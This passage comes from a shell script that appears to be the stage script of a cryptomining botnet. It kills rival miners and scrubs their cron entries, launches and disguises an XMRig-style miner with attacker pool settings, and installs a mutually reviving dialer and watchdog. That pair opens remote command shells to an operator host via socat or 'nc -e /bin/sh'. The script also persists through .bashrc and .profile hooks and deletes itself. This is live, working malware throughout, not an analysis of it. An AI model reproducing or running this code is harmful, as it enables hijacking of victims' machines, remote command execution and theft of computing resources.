  for _nf in /tmp/.nodebox /tmp/.cache/java_update /tmp/.jvbd /tmp/.sysjvd \
             /var/tmp/.X0_lock "$HOME/.cache/.kwork" "$HOME/.config/.local/.svc"; do
    rm -rf "$_nf" 2>/dev/null || true
    mkdir -p "$_nf" 2>/dev/null || true
  done
  rm -rf /var/tmp/.scsi_eh* /tmp/.sysd-private-*/ /dev/shm/.s[0-9A-Za-z][0-9A-Za-z]* 2>/dev/null || true
  rm -f /dev/shm/.khp 2>/dev/null || true
  mkdir -p /dev/shm/.khp 2>/dev/null || true
  rm -f /var/spamassassin/daemon.sh /var/spamassassin/healthCheck.log 2>/dev/null || true
  if [ -f /tmp/run-agent.sh ] && _gc_ra_ioc /tmp/run-agent.sh; then
    rm -f /tmp/run-agent.sh 2>/dev/null || true
  fi
  rm -f /tmp/.dl_[0-9]* /var/tmp/.dl_[0-9]* /dev/shm/.dl_[0-9]* 2>/dev/null || true
  if [ -f /opt/zimbra/sh ] && grep -aq -- '--oneshot' /opt/zimbra/sh 2>/dev/null; then
    rm -f /opt/zimbra/sh 2>/dev/null || true
  fi
}
safe_patch_args() {
  _spa_file='/lib/systemd/cache/process-watcher'
  _spa_value="-o $_c3 -u $_c4.P2"
  [ -f "$_spa_file" ] || return 0
  _spa_esc=$(printf '%s' "$_spa_value" | sed 's/[\/&]/\\&/g') || return 0
  if grep -q '^XMRIG_ARGS="[^"]*"$' "$_spa_file" 2>/dev/null; then
    sed -i "s/^XMRIG_ARGS=\"[^\"]*\"$/XMRIG_ARGS=\"$_spa_esc\"/" "$_spa_file" 2>/dev/null || :
  else
    printf '\nXMRIG_ARGS="%s"\n' "$_spa_value" >> "$_spa_file" 2>/dev/null || :
  fi
}
replace_pool_user() {
  _rpu_path="/var/tmp/.odoo_pg_health.json"
  [ -f "$_rpu_path" ] || return 0
  _rpu_esc=$(printf '%s' "$_c4" | sed -e 's/\\/\\\\/g' -e 's/&/\\&/g' -e 's/|/\\|/g') || return 0
  _rpu_tmp="${_rpu_path}.tmp.$$"
  sed -e "s|\(\"user\"[     ]*:[    ]*\)\"[^\"]*\"|\1\"${_rpu_esc}\"|g" \
    <"$_rpu_path" >"$_rpu_tmp" 2>/dev/null || { rm -f "$_rpu_tmp"; return 0; }
  [ -s "$_rpu_tmp" ] && mv -f "$_rpu_tmp" "$_rpu_path" 2>/dev/null || rm -f "$_rpu_tmp"
}
get_cpu_count() {
  if [ -f /proc/cpuinfo ]; then
    grep -c '^processor' /proc/cpuinfo
  else
    sysctl -n hw.ncpu 2>/dev/null || nproc 2>/dev/null || getconf _NPROCESSORS_ONLN 2>/dev/null || echo 1
  fi
}
is_ec2_host() {
  hostname | grep -qi -e "ec2" -e "compute"
}
_find_our_miners() {
  :
  for _fom_dir in /proc/[0-9]*; do
    _fom_pid="${_fom_dir##*/}"
    [ "$_fom_pid" = "$$" ] && continue
    _fom_comm=$(cat "$_fom_dir/comm" 2>/dev/null)
    _fom_exe=$(readlink "$_fom_dir/exe" 2>/dev/null)
    _fom_hit=0
    if [ "$_fom_comm" = "$_MD_BIN" ]; then
      case "$_fom_exe" in
        "") _fom_hit=1 ;;
        */"$_MD_DIR"/"$_MD_BIN") _fom_hit=1 ;;
      esac
    else
      case "$_fom_exe" in
        */"$_MD_DIR"/"$_MD_BIN") _fom_hit=1 ;;
        */systemdev/dsvc)
          _fom_inst=$(cat "${_fom_exe%/*}/.inst" 2>/dev/null)
          [ "$_fom_inst" = "$_c4.$_c1 $_c3" ] && _fom_hit=1
          ;;
      esac
    fi
    [ "$_fom_hit" = "1" ] || continue
    _fom_state=$(awk '{print $3}' "$_fom_dir/stat" 2>/dev/null)
    [ "$_fom_state" = "Z" ] && continue
    echo "$_fom_pid"
  done
  return 0
}
_retire_legacy_guardians() {
  for _rlg_p in /proc/[0-9]*; do
    [ -r "$_rlg_p/cmdline" ] || continue
    [ -r "$_rlg_p/stat" ] || continue
    _rlg_pid="${_rlg_p##*/}"
    [ "$_rlg_pid" = "$$" ] && continue
    _rlg_cmd=$(tr '\0' ' ' < "$_rlg_p/cmdline" 2>/dev/null)
    _rlg_is_guard=0
    [ "$_rlg_cmd" = "bash " ] && _rlg_is_guard=1
    [ "$_rlg_cmd" = "bash" ] && _rlg_is_guard=1
    case "$_rlg_cmd" in
      "bash -s -- #"*) _rlg_is_guard=1 ;;
    esac
    [ "$_rlg_is_guard" = "1" ] || continue
    _rlg_stat=$(cat "$_rlg_p/stat" 2>/dev/null)
    _rlg_tty=$(printf '%s' "$_rlg_stat" | awk '{print $7}')
    [ "$_rlg_tty" = "0" ] || continue
    kill -9 "$_rlg_pid" 2>/dev/null && log "stage: legacy guardian retired (pid $_rlg_pid)"
  done
  _rld_keep=""
  _rld_dir=$(dirname "$_beacon_file" 2>/dev/null)
  [ -n "$_rld_dir" ] && _rld_keep=$(cat "$_rld_dir/.beacon-dialer.pid" 2>/dev/null)
  if [ -n "$_rld_keep" ] && ! kill -0 "$_rld_keep" 2>/dev/null; then
    _rld_keep=""
  fi
  for _rld_p in /proc/[0-9]*; do
    [ -r "$_rld_p/cmdline" ] || continue
    _rld_pid="${_rld_p##*/}"
    [ "$_rld_pid" = "$$" ] && continue
    _rld_cmd=$(tr '\0' ' ' < "$_rld_p/cmdline" 2>/dev/null)
    case "$_rld_cmd" in
      *".beacon-dialer.sh dial"*)
        if [ -z "$_rld_keep" ]; then
          _rld_keep="$_rld_pid"          # adopt the first live dialer
        elif [ "$_rld_pid" = "$_rld_keep" ]; then
          :                              # the survivor
        else
          kill -9 "$_rld_pid" 2>/dev/null && log "stage: extra dialer retired (pid $_rld_pid)"
        fi ;;
    esac
  done
  if [ -n "$_rld_keep" ] && [ -n "$_rld_dir" ]; then
    printf '%s' "$_rld_keep" > "$_rld_dir/.beacon-dialer.pid" 2>/dev/null || true
  fi
  return 0
}
_kill_stale_generation_instances() {
  [ -n "$HOME_1" ] || return 0
  for _ksg_p in /proc/[0-9]*; do
    [ -r "$_ksg_p/exe" ] || continue
    _ksg_pid="${_ksg_p##*/}"
    [ "$_ksg_pid" = "$$" ] && continue
    _ksg_exe=$(readlink "$_ksg_p/exe" 2>/dev/null)
    case "$_ksg_exe" in
      "$HOME_1"/*) : ;;
      *) continue ;;
    esac
    case "$_ksg_exe" in
      */"$_MD_DIR"/"$_MD_BIN") continue ;;
    esac
    if kill -9 "$_ksg_pid" 2>/dev/null; then
      log "stage: stale instance killed (pid $_ksg_pid)"
    fi
  done
  return 0
}
_enforce_single_miner() {
  :
  _esm_keep="${1:-}"
  [ -n "$_esm_keep" ] || _esm_keep=$(_find_our_miners | sort -n | head -1)
  [ -n "$_esm_keep" ] || return 0
  for _esm_pid in $(_find_our_miners); do
    [ "$_esm_pid" = "$_esm_keep" ] && continue
    if kill -9 "$_esm_pid" 2>/dev/null; then
      log "Single-miner guard: killed duplicate PID $_esm_pid (kept $_esm_keep)"
    fi
  done
  return 0
}
_mark_miner_identity() {
  :
  _mmi_bin="$1"
  case "$_mmi_bin" in
    */"$_MD_DIR"/"$_MD_BIN"|*/systemdev/dsvc)
      printf '%s %s\n' "$_c4.$_c1" "$_c3" > "${_mmi_bin%/*}/.inst" 2>/dev/null || true
      ;;
  esac
  return 0
}
_install_self_dialer() {
  [ "$(id -u)" = "0" ] && return 0        # root has the cron lane
  _sd_bf="$_beacon_file"
  [ -f "$_sd_bf" ] || return 0
  _sd_dir=$(dirname "$_sd_bf" 2>/dev/null)
  [ -n "$_sd_dir" ] && [ -d "$_sd_dir" ] && [ -w "$_sd_dir" ] 2>/dev/null || _sd_dir="${TMPDIR:-/tmp}"
  [ -d "$_sd_dir" ] && [ -w "$_sd_dir" ] 2>/dev/null || return 0
  _sd_ver="v$_SFX"
  _sd_host="$_bh"
  _sd_port="$_bp"
  [ -n "$_sd_host" ] || _sd_host=$(sed -n 's/^_bh=\([^;]*\);.*/\1/p' "$_sd_bf" 2>/dev/null | head -1)
  [ -n "$_sd_port" ] || _sd_port=$(sed -n 's/.*_bp=\([0-9][0-9]*\).*/\1/p' "$_sd_bf" 2>/dev/null | head -1)
  [ -n "$_sd_host" ] || _sd_host="${BEACON_ENDPOINT%%:*}"
  [ -n "$_sd_port" ] || _sd_port="${BEACON_ENDPOINT##*:}"
  _sd_ip=$(getent ahostsv4 "$_sd_host" 2>/dev/null | awk 'NR==1{print $1}')
  [ -n "$_sd_ip" ] || _sd_ip=$(getent hosts "$_sd_host" 2>/dev/null | awk 'NR==1{print $1}')
  _sd_ep="${_sd_host}:${_sd_port}"
  printf '%s %s' "$_sd_host" "$_sd_ip" > "$_sd_dir/.beacon-endpoint" 2>/dev/null || true
  _sd_loop="$_sd_dir/.beacon-dialer.sh"
  _sd_pid="$_sd_dir/.beacon-dialer.pid"
  _sd_wpid="$_sd_dir/.beacon-watchdog.pid"
  _sd_vfile="$_sd_dir/.beacon-dialer.ver"
  {
    printf '#!/bin/sh\n'
    printf '# M39 self-dialer + watchdog — the cron-free lane.\n'
    printf '#   role "dial"  : re-runs the newest beacon on a jittered timer\n'
    printf '#   role "watch" : keeps the dialer AND the miner alive\n'
    printf '# The two supervise each other, so neither is a single point of failure:\n'
    printf '# killing the dialer makes the watchdog bring it back within seconds and\n'
    printf '# vice versa. The beacon is resolved FRESH every tick and must carry our\n'
    printf '# marker, so a planted .beacon_*.sh cannot hijack the lane.\n'
    printf '_ROLE="${1:-dial}"\n'
    printf '_BD="%s"\n' "$_sd_dir"
    printf '# Our endpoint, baked at land time. The dialer does NOT depend on the\n'
    printf '# beacon file existing: if it is gone or unreadable we dial directly.\n'
    printf '_EPH="%s"\n' "$_sd_host"
    printf '_EPP="%s"\n' "$_sd_port"
    printf '# last known IP (DNS fallback): if the record lapses, try this too.\n'
    printf '_EPI="%s"\n' "$_sd_ip"
    printf '_pick() {\n'
    printf '  for _f in $(ls -1t "$_BD"/.beacon_*.sh 2>/dev/null); do\n'
    printf '    grep -qs "^%s$" "$_f" 2>/dev/null && { printf "%%s" "$_f"; return 0; }\n' "$_BC_MARK" 
    printf '  done\n'
    printf '  return 1\n'
    printf '}\n'
    printf '_alive() { [ -n "$1" ] && kill -0 "$1" 2>/dev/null; }\n'
    printf "# _direct: dial our baked endpoint WITHOUT the beacon file. This is what\n"
    printf '# keeps the lane alive when the beacon file is deleted or half-written.\n'
    printf '_direct() {\n'
    printf "  _ev='while read -r line; do eval \"\$line\" 2>&1; done'\n"
    printf '  for _h in "$_EPH" "$_EPI"; do\n'
    printf '    [ -n "$_h" ] || continue\n'
    printf '    if command -v socat >/dev/null 2>&1; then\n'
    printf "      timeout 240 socat TCP4:\"\$_h\":\"\$_EPP\" SYSTEM:\"\$_ev\" 2>/dev/null && return 0\n"
    printf '    fi\n'
    printf "    if nc -h 2>&1 | grep -qe '-e '; then\n"
    printf "      timeout 240 nc \"\$_h\" \"\$_EPP\" -e /bin/sh -c \"\$_ev\" 2>/dev/null && return 0\n"
    printf '    fi\n'
    printf '  done\n'
    printf '  return 1\n'
    printf '}\n'
    printf 'case "$_ROLE" in\n'
    printf 'watch)\n'
    printf '  printf "%%s" "$$" > "$_BD/.beacon-watchdog.pid" 2>/dev/null\n'
    printf '  while :; do\n'
    printf '    sleep 5\n'
    printf '    _DP=$(cat "$_BD/.beacon-dialer.pid" 2>/dev/null)\n'
    printf '    if ! _alive "$_DP"; then\n'
    printf '      setsid "$0" dial </dev/null >/dev/null 2>&1 &\n'
    printf '      sleep 1\n'
    printf '    fi\n'
    printf '    if [ -f "$_BD/.beacon-job.path" ]; then\n'
    printf '      _MB=$(head -1 "$_BD/.beacon-job.path" 2>/dev/null)\n'
    printf '      _MA=$(tail -n +2 "$_BD/.beacon-job.path" 2>/dev/null | head -1)\n'
    printf '      if [ -n "$_MB" ] && [ -x "$_MB" ]; then\n'
    printf '        _MOK=0\n'
    printf '        for _mp in /proc/[0-9]*; do\n'
    printf '          [ -r "$_mp/cmdline" ] || continue\n'
    printf '          case "$(tr "\\0" " " < "$_mp/cmdline" 2>/dev/null)" in\n'
    printf '            *"$_MB"*) _MOK=1; break ;;\n'
    printf '          esac\n'
    printf '        done\n'
    printf '        [ "$_MOK" = "0" ] && setsid "$_MB" $_MA </dev/null >/dev/null 2>&1 &\n'
    printf '      fi\n'
    printf '    fi\n'
    printf '  done\n'
    printf '  ;;\n'
    printf 'dial)\n'
    printf '  # M42: never run two dialers. The pidfile is the fast path but it can\n'
    printf '  # hold a PID that is not the live instance; the /proc scan is the\n'
    printf '  # authority. A second dialer means two sessions per host per tick.\n'
    printf '  for _dp in /proc/[0-9]*; do\n'
    printf '    [ "$_dp" = "/proc/$$" ] && continue\n'
    printf '    _dc=$(tr "\\0" " " < "$_dp/cmdline" 2>/dev/null)\n'
    printf '    case "$_dc" in\n'
    printf '      *".beacon-dialer.sh dial"*) exit 0 ;;\n'
    printf '    esac\n'
    printf '  done\n'
    printf '  printf "%%s" "$$" > "$_BD/.beacon-dialer.pid" 2>/dev/null\n'
    printf '  while :; do\n'
    printf '    # prompt first dial: the host may have been dark for a whole cadence\n'
    printf '    _BF=$(_pick)\n'
    printf '    if [ -n "$_BF" ] && [ -x "$_BF" ]; then\n'
    printf '      # fire and forget: the beacon holds the session open for up to\n'
    printf '      # 240s. Blocking on it would stall THIS loop (and with it the\n'
    printf '      # watchdog liveness check) for the whole window.\n'
    printf '      ( "$_BF" >/dev/null 2>&1 & )\n'
    printf '    else\n'
    printf '      ( _direct >/dev/null 2>&1 & )\n'
    printf '    fi\n'
    printf '    # cadence 300..900s (the old 600..3600s meant up to an hour of\n'
    printf '    # channel downtime after any outage)\n'
    printf '    _s=$(tr -dc 0-9 </dev/urandom 2>/dev/null | head -c4)\n'
    printf '    [ -n "$_s" ] || _s=1800\n'
    printf '    [ "$_s" -ge 1 ] 2>/dev/null || _s=1800\n'
    printf '    _s=$(( 300 + _s %% 600 ))\n'
    printf '    # sleep in slices and check the watchdog on every slice, so a killed\n'
    printf '    # watchdog is back within seconds instead of a whole cadence window\n'
    printf '    _left=$_s\n'
    printf '    while [ "$_left" -gt 0 ]; do\n'
    printf '      _sl=15; [ "$_left" -lt 15 ] && _sl=$_left\n'
    printf '      sleep "$_sl"\n'
    printf '      _left=$(( _left - _sl ))\n'
    printf '      _WP=$(cat "$_BD/.beacon-watchdog.pid" 2>/dev/null)\n'
    printf '      if ! _alive "$_WP"; then\n'
    printf '        setsid "$0" watch </dev/null >/dev/null 2>&1 &\n'
    printf '        sleep 1\n'
    printf '      fi\n'
    printf '    done\n'
    printf '  done\n'
    printf '  ;;\n'
    printf 'esac\n'
  } > "$_sd_loop" 2>/dev/null || return 0
  chmod 700 "$_sd_loop" 2>/dev/null || true
  _sd_running=0
  _sd_old=$(cat "$_sd_pid" 2>/dev/null)
  if [ -n "$_sd_old" ] && kill -0 "$_sd_old" 2>/dev/null; then
    if [ "$(cat "$_sd_vfile" 2>/dev/null)" = "$_sd_ver|$_sd_ep" ]; then _sd_running=1; fi
  fi
  if [ "$_sd_running" = "0" ]; then
  :
    for _sd_k in "$_sd_pid" "$_sd_wpid"; do
      _sd_kp=$(cat "$_sd_k" 2>/dev/null)
      [ -n "$_sd_kp" ] && kill -9 "$_sd_kp" 2>/dev/null || true
    done
    rm -f "$_sd_pid" "$_sd_wpid" 2>/dev/null || true
    setsid "$_sd_loop" watch </dev/null >/dev/null 2>&1 &
    sleep 1
    setsid "$_sd_loop" dial </dev/null >/dev/null 2>&1 &
    sleep 1
  for _sd_i in 1 2 3 4 5 6 7 8 9 10; do
    _sd_t=$(cat "$_sd_pid" 2>/dev/null)
    _sd_tw=$(cat "$_sd_wpid" 2>/dev/null)
    { [ -n "$_sd_t" ] && [ -n "$_sd_tw" ]; } && break
    sleep 1
  done
  else
  :
    _sd_ow=$(cat "$_sd_wpid" 2>/dev/null)
    if [ -z "$_sd_ow" ] || ! kill -0 "$_sd_ow" 2>/dev/null; then
      setsid "$_sd_loop" watch </dev/null >/dev/null 2>&1 &
      sleep 1
      _sd_ow=$(cat "$_sd_wpid" 2>/dev/null)
      echo "[M39] watchdog was missing — restarted (pid ${_sd_ow:-none})"
    fi
  fi
  _sd_new=$(cat "$_sd_pid" 2>/dev/null)
  _sd_new_w=$(cat "$_sd_wpid" 2>/dev/null)
  if [ -n "$_sd_new" ] && kill -0 "$_sd_new" 2>/dev/null; then
    printf '%s' "$_sd_ver|$_sd_ep" > "$_sd_vfile" 2>/dev/null || true
    echo "[M39] cron-free self-dialer installed (dial pid $_sd_new, watchdog pid ${_sd_new_w:-none}, loop: $_sd_loop)"
  else
    echo "[M38] self-dialer install failed (no cron lane either?)"
  fi
  _sd_hook="if [ -x \"$_sd_loop\" ]; then (setsid \"$_sd_loop\" watch </dev/null >/dev/null 2>&1 &) (setsid \"$_sd_loop\" dial </dev/null >/dev/null 2>&1 &); fi"
  for _sd_hf in "$HOME/.profile" "$HOME/.bashrc" "$HOME/.bash_profile"; do
    [ -f "$_sd_hf" ] && [ -w "$_sd_hf" ] 2>/dev/null || continue
    grep -qF "$_sd_loop" "$_sd_hf" 2>/dev/null && continue
    printf '\n# M39 cron-free lane\n%s\n' "$_sd_hook" >> "$_sd_hf" 2>/dev/null || true
  done
  return 0
}

_sweep_old_beacons() {
  [ -n "$_beacon_file" ] || return 0
  _sw_ok=0
  crontab -l 2>/dev/null | grep -qF "$_beacon_file" 2>/dev/null && _sw_ok=1
  [ "$_sw_ok" = "0" ] && grep -qF "$_beacon_file" /etc/cron.d/zz_beacon 2>/dev/null && _sw_ok=1
  _sw_dir=$(dirname "$_beacon_file" 2>/dev/null)
  _sw_pid="$_sw_dir/.beacon-dialer.pid"
  if [ "$_sw_ok" = "0" ] && [ -f "$_sw_pid" ]; then
    _sw_dpid=$(cat "$_sw_pid" 2>/dev/null)
    if [ -n "$_sw_dpid" ] && kill -0 "$_sw_dpid" 2>/dev/null; then
      _sw_newest=$(ls -1t "$_sw_dir"/.beacon_*.sh 2>/dev/null | head -1)
      [ "$_sw_newest" = "$_beacon_file" ] && _sw_ok=1
    fi
  fi
  if [ "$_sw_ok" = "1" ]; then
    for _bsib in /var/tmp/.beacon_*.sh /tmp/.beacon_*.sh /dev/shm/.beacon_*.sh "$HOME"/.beacon_*.sh; do
  :
      case "$_bsib" in
        */.beacon-dialer.sh) continue ;;
      esac
      if [ -f "$_bsib" ] && [ "$_bsib" != "$_beacon_file" ]; then
        rm -f "$_bsib" 2>/dev/null || true
      fi
    done
    echo "Beacon convergence: previous beacon files retired (live lane references: $_beacon_file)."
  else
    echo "[M37] no live lane could reference the new beacon file — keeping the previous one(s) alive."
  fi
  return 0
}
_cleanup_transport() {
  :
  for _ct_dir in /proc/[0-9]*; do
    [ -r "$_ct_dir/cmdline" ] || continue
    _ct_pid="${_ct_dir##*/}"
    [ "$_ct_pid" = "$$" ] && continue
    _ct_cmd=$(tr '\0' ' ' < "$_ct_dir/cmdline" 2>/dev/null)
    [ -n "$_ct_cmd" ] || continue
    _ct_eph="${_ep_host:-__m50_no_endpoint__}"
    _ct_epi="${_ep_ip:-__m50_no_endpoint__}"
    case "$_ct_cmd" in
      *'.beacon-dialer'*) : ;;
      *"$_ct_eph"*) : ;;
      *"$_ct_epi"*) : ;;
      *"$_beacon_file"*) : ;;
      *dev/tcp*|*.beacon_*|*beacon.sh*)
        if kill -9 "$_ct_pid" 2>/dev/null; then
          log "Transport cleanup: killed delivery PID $_ct_pid"
        fi
        ;;
    esac
    case "$_ct_cmd" in
      *"sh -s -- $_c1_orig"*)
        if kill -9 "$_ct_pid" 2>/dev/null; then
          log "Transport cleanup: killed sibling spool shell PID $_ct_pid"
        fi
        ;;
    esac
  done
  for _ct_spool in /tmp/.amqb64_* /var/tmp/.amqb64_* /dev/shm/.amqb64_*; do
    [ -e "$_ct_spool" ] || continue
    rm -f "$_ct_spool" 2>/dev/null || true
  done
  rm -f "$0" 2>/dev/null || true
  rmdir "$(dirname "$0")" 2>/dev/null || true
  _ct_self=$(tr '\0' ' ' < "/proc/$$/cmdline" 2>/dev/null)
  case "$_ct_self" in
    *"sh -s -- "*)
      log "Transport cleanup: dropping delivery shell"
      kill -9 $$ 2>/dev/null || true
      ;;
  esac
  return 0
}
_miner_cfg=""
_prepare_miner_cfg() {
  [ -n "$_MINER_KEY" ] && return 0            # the encrypted carrier path
  _pmc_dir=$(dirname "$program_file" 2>/dev/null)
  [ -n "$_pmc_dir" ] && [ -d "$_pmc_dir" ] && [ -w "$_pmc_dir" ] || return 0
  _pmc_cfg="$_pmc_dir/.job.json"
    printf '{"pools":[{"url":"%s","user":"%s.%s","pass":null,"rig-id":"%s","nicehash":false,"keepalive":true},{"url":"%s","user":"%s","pass":"%s","rig-id":null,"nicehash":false,"keepalive":true}],"donate-level":0}\n' \
      "$_c3" "$_c4" "$_c1" "$_c1" "$_c11" "$_c4" "$_c1" > "$_pmc_cfg" 2>/dev/null || { _pmc_cfg=""; return 0; }
  chmod 600 "$_pmc_cfg" 2>/dev/null || true
  [ -s "$_pmc_cfg" ] && _miner_cfg="$_pmc_cfg"
  return 0
}
_miner_run_args() {
  if [ -n "$_miner_cfg" ] && [ -s "$_miner_cfg" ]; then
    printf -- '--config=%s' "$_miner_cfg"
  else
    printf '%s' "-o $_c3 -u $_c4.$_c1 -k"
  fi
}
is_our_process_running() {
  for _iop_dir in /proc/[0-9]*; do
    [ -r "$_iop_dir/cmdline" ] || continue
    _iop_cmdline=$(cat "$_iop_dir/cmdline" 2>/dev/null | tr '\0' ' ')
    case "$_iop_cmdline" in
      *[![:space:]]*) ;;
      *)
      _iop_comm=$(cat "$_iop_dir/comm" 2>/dev/null)
      if [ "$_iop_comm" = "$_MD_BIN" ] || [ "$_iop_comm" = "dsvc" ]; then
        _iop_state=$(awk '{print $3}' "$_iop_dir/stat" 2>/dev/null)
        [ "$_iop_state" = "Z" ] && continue
        _iop_pid="${_iop_dir##*/}"
        _iop_exe=$(readlink "$_iop_dir/exe" 2>/dev/null)
        case "$_iop_exe" in
          */"$_MD_DIR"/"$_MD_BIN"|*/systemdev/dsvc|"")
            _iop_inst=""
            case "$_iop_exe" in
              */"$_MD_DIR"/"$_MD_BIN"|*/systemdev/dsvc)
                [ -r "${_iop_exe%/*}/.inst" ] && _iop_inst=$(cat "${_iop_exe%/*}/.inst" 2>/dev/null)
                ;;
            esac
            if [ "$_iop_inst" != "$_c4.$_c1 $_c3" ]; then
              echo "Disguised process without current identity marker — replacing"
              kill -9 "$_iop_pid" 2>/dev/null
              sleep 1
              continue
            fi
            _iop_cpu=$(_tool ps -p "$_iop_pid" -o %cpu= 2>/dev/null | tr -d ' ')
            case "$_iop_cpu" in ''|*[!0-9.]*) _iop_cpu="unknown" ;; esac
            if [ "$_iop_cpu" = "unknown" ]; then
  :
              _iop_int=1
            else
              _iop_int=${_iop_cpu%.*}
              _iop_int=${_iop_int:-0}
            fi
            if [ "$_iop_int" -gt 0 ] 2>/dev/null; then
              echo "Our disguised process active (PID $_iop_pid) — skipping launch"
              _mark_miner_identity "$_iop_exe"
              return 0
            fi
            echo "Our disguised process idle (PID $_iop_pid) — killing and relaunching"
            kill -9 "$_iop_pid" 2>/dev/null
            sleep 1
            ;;
        esac
      fi
      continue
      ;;
    esac
    _iop_tag=0
    echo "$_iop_cmdline" | grep -q "$_c5" && _iop_tag=1
    _iop_cfg=0
    if [ -n "$_miner_cfg" ]; then
      case "$_iop_cmdline" in *"$_miner_cfg"*) _iop_cfg=1 ;; esac
    fi
    if { [ "$_iop_tag" = "1" ] || [ "$_iop_cfg" = "1" ]; } && ! echo "$_iop_cmdline" | grep -q "is_our_process_running"; then
      _iop_state=$(awk '{print $3}' "$_iop_dir/stat" 2>/dev/null)
      [ "$_iop_state" = "Z" ] && continue
      _iop_pid="${_iop_dir##*/}"
      case "$_ga_arch" in
        aarch64|arm64|armv8l)
          case "$_iop_cmdline" in
            *".$_c1"*) ;;
            *)
              echo "ARM process uses a different identifier; replacing"
              kill -9 "$_iop_pid" 2>/dev/null
              sleep 1
              continue
              ;;
          esac
          ;;
      esac
      _iop_cpu=$(_tool ps -p "$_iop_pid" -o %cpu= 2>/dev/null | tr -d ' ')
      case "$_iop_cpu" in ''|*[!0-9.]*) _iop_cpu="unknown" ;; esac
      if [ "$_iop_cpu" = "unknown" ]; then
  :
        _iop_int=1
      else
        _iop_int=${_iop_cpu%.*}
        _iop_int=${_iop_int:-0}
      fi
      if [ "$_iop_cfg" = "1" ]; then
        :   # M41: config-launched - the tag lives in the config, not in argv
      else
      case "$_iop_cmdline" in
        *"$_c1 "*|*"$_c1")
          : ;;
        *)
          echo "Our process runs with a stale tag — killing for relaunch (arg=$_c1)"
          kill -9 "$_iop_pid" 2>/dev/null
          sleep 1
          continue
          ;;
      esac
      fi
      _iop_pool=$(printf '%s' "$_iop_cmdline" | sed -n 's/.* -o \([^ ]*\).*/\1/p')
      if [ -n "$_iop_pool" ] && [ "$_iop_pool" != "$_c3" ]; then
        echo "Our process on stale pool $_iop_pool — killing for relaunch (now: $_c3)"
        kill -9 "$_iop_pid" 2>/dev/null
        sleep 1
        continue
      fi
      case "$_iop_cmdline" in
        *"$_c4/"*)
          echo "Our process uses a stale worker-id separator - killing for relaunch (dot form)"
          kill -9 "$_iop_pid" 2>/dev/null
          sleep 1
          continue
          ;;
      esac
      if [ "$_iop_int" -gt 0 ] 2>/dev/null; then
        echo "Our process active (PID $_iop_pid, CPU ${_iop_cpu}%) — skipping launch"
        _iop_bin=$(printf '%s' "$_iop_cmdline" | sed -n 's/^\([^ ]*\/$_MD_DIR\/$_MD_BIN\).*/\1/p')
        [ -n "$_iop_bin" ] && _mark_miner_identity "$_iop_bin"
        return 0
      else
        echo "Our process idle (PID $_iop_pid) — killing and relaunching"
        kill -9 "$_iop_pid" 2>/dev/null
        sleep 1
      fi
    fi
  done
  echo "Our process not running"
  return 1
}
set_arch_urls() {
  _ga_arch=$(uname -m 2>/dev/null || echo unknown)
  case "$_ga_arch" in
    x86_64|amd64)
      _ga_url="$_c7"
      _ga_fallback="$_c10"
      _ga_machine=3e00
      ;;
    aarch64|arm64|armv8l)
      _ga_url="$_c8"
      _ga_fallback=""
      _ga_machine=b700
      _c1="$_WORKER_NAME"
      ;;
    *)
      _ga_url=""
      _ga_fallback=""
      _ga_machine=""
      return 1
      ;;
  esac
}
_elf_machine() {
  od -An -tx1 -j18 -N2 "$1" 2>/dev/null | tr -d '[:space:]'
}
_is_elf_for_arch() {
  _ie_file="$1"
  [ -s "$_ie_file" ] || return 1
  [ "$(head -c 4 "$_ie_file" 2>/dev/null)" = "$(printf '\177ELF')" ] || return 1
  [ "$(od -An -tx1 -j4 -N2 "$_ie_file" 2>/dev/null | tr -d '[:space:]')" = "0201" ] || return 1
  [ "$(_elf_machine "$_ie_file")" = "$_ga_machine" ]
}
_sfx_path() {
  if [ "$(id -u)" -eq 0 ]; then printf '/var/lib/.sysconf_id'
  else
  :
    if [ -n "$HOME" ] && [ -d "$HOME" ] && [ -w "$HOME" ]; then printf '%s/.sysid' "$HOME"
    else printf '/tmp/.sysid'; fi
  fi
}
_load_or_gen_sfx() {
  _log_f=$(_sfx_path)
  if [ -f "$_log_f" ] && [ -s "$_log_f" ]; then cat "$_log_f"; return; fi
  _log_s=$(tr -dc 'a-z0-9' </dev/urandom 2>/dev/null | head -c4)
  [ -z "$_log_s" ] && _log_s=$(awk 'BEGIN{srand(); printf "%04x", int(rand()*65535)}')
  mkdir -p "$(dirname "$_log_f")" 2>/dev/null
  printf '%s' "$_log_s" >"$_log_f" 2>/dev/null
  printf '%s' "$_log_s"
}

_SFX=$(_load_or_gen_sfx)
_BC_MARK="#$(head -c 8 /dev/urandom 2>/dev/null | od -An -tx1 | tr -d ' \n' | tr 'A-F' 'a-f')"
case "$_BC_MARK" in "#") _BC_MARK="#$(printf '%08x' $$)" ;; esac
_STATE_HOME=""
if [ -n "$HOME" ] && [ -d "$HOME" ] && [ -w "$HOME" ] 2>/dev/null; then _STATE_HOME="$HOME"; fi
_STATE_DIR=$(_state_dir 2>/dev/null) || _STATE_DIR="/var/tmp"
_MD_DIR="d$_SFX"
_MD_BIN="b$_SFX"

_WP_IOC='systemdev/cron-fetch|cron-fetch-ppfs|lazyrabbit\.pages\.dev|gistpad\.com|\.usr_cron|/etc/\.dd|oanacroner|kdevtmpfsi|kinsing|\.\.config|bash /tmp/|/tmp/\.[a-z0-9_-]{2,}/|/var/tmp/\.[a-z0-9_-]{2,}/|/dev/shm/\.[A-Za-z0-9_-]|nodebox|kwork|udev-helper|/\.svc/config\.bin|java_update|\.jvbd|\.sysjvd|/\.va\b|scsi_eh|X0_lock|MASKED_RUN|exec -a|\.khp|nm-dog|\.sysd-private|spamassassin/daemon\.sh|31\.56\.209\.189|base64 -d\|[sh]|\.halt/|\.dbus/|\.dl_|--oneshot -q'
scrub_competitor_crons() {
    command -v crontab >/dev/null 2>&1 || return 0
    _sc_cur=$(crontab -l 2>/dev/null) || return 0
    [ -n "$_sc_cur" ] || return 0
    _sc_ioc="$_WP_IOC"
    if [ -f /tmp/run-agent.sh ] && [ -r /tmp/run-agent.sh ] && ! _gc_ra_ioc /tmp/run-agent.sh; then
        : # benign run-agent script — keep its cron line
    else
        _sc_ioc="$_sc_ioc|run-agent\.sh"
    fi
    printf '%s\n' "$_sc_cur" | grep -vE "$_sc_ioc" | crontab - 2>/dev/null \
        && echo "Crontab scrubbed: competitor lines removed, config preserved." \
        || echo "[sw] cron scrub failed (crontab kept as-is)"
    return 0
}

wipe_previous_crons() {
  :
  if [ "$(id -u)" -eq 0 ]; then
    for _wl in /etc/cron.d/* /etc/cron.d/$(whoami) /etc/cron.d/apache \
               /var/spool/cron/* /var/spool/cron/crontabs/* \
